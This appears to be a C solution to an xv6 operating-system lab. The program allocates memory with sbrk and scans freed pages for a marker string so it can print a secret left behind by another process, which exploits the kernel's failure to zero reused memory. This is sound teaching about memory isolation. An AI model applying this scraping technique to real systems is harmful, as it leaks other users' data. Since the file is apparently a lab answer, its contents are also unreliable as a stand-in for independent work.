#include "kernel/types.h"
#include "user/user.h"

#define DATASIZE (8*4096)

int main(int argc, char *argv[])
{
    // Allocate the same size as secret's data array
    char *memory = sbrk(DATASIZE);
    if(memory == (char*)-1) {
        fprintf(2, "sbrk failed\n");
        exit(1);
    }

    // Look for the pattern that secret.c creates
    // secret.c does: 
    //   strcpy(data, "This may help.");
    //   strcpy(data + 16, argv[1]);
    
    // So we look for "This may help." followed by our secret
    for(int i = 0; i < DATASIZE - 32; i++) {
        // Check for "This may help." string
        if(memory[i] == 'T' && memory[i+1] == 'h' && memory[i+2] == 'i' && 
           memory[i+3] == 's' && memory[i+4] == ' ' && memory[i+5] == 'm' &&
           memory[i+6] == 'a' && memory[i+7] == 'y' && memory[i+8] == ' ' &&
           memory[i+9] == 'h' && memory[i+10] == 'e' && memory[i+11] == 'l' &&
           memory[i+12] == 'p' && memory[i+13] == '.') {
            
            // Found the marker! The secret should be at offset +16 from here
            char *secret_start = &memory[i + 16];
            
            // Print the secret (it's null-terminated)
            for(int j = 0; j < DATASIZE - (i + 16); j++) {
                if(secret_start[j] == 0) break;
                write(1, &secret_start[j], 1);
            }
            write(1, "\n", 1);
            exit(0);
        }
    }

    // If not found with first strategy, try allocating more memory
    // Sometimes the freed pages might be in a different location
    for(int attempt = 0; attempt < 3; attempt++) {
        char *more_mem = sbrk(4096);
        if(more_mem == (char*)-1) break;
        
        for(int i = 0; i < 4096 - 32; i++) {
            if(more_mem[i] == 'T' && more_mem[i+1] == 'h' && more_mem[i+2] == 'i' && 
               more_mem[i+3] == 's' && more_mem[i+4] == ' ' && more_mem[i+5] == 'm' &&
               more_mem[i+6] == 'a' && more_mem[i+7] == 'y' && more_mem[i+8] == ' ' &&
               more_mem[i+9] == 'h' && more_mem[i+10] == 'e' && more_mem[i+11] == 'l' &&
               more_mem[i+12] == 'p' && more_mem[i+13] == '.') {
                
                char *secret_start = &more_mem[i + 16];
                for(int j = 0; j < 4096 - (i + 16); j++) {
                    if(secret_start[j] == 0) break;
                    write(1, &secret_start[j], 1);
                }
                write(1, "\n", 1);
                exit(0);
            }
        }
    }

    fprintf(2, "Secret not found\n");
    exit(1);
}
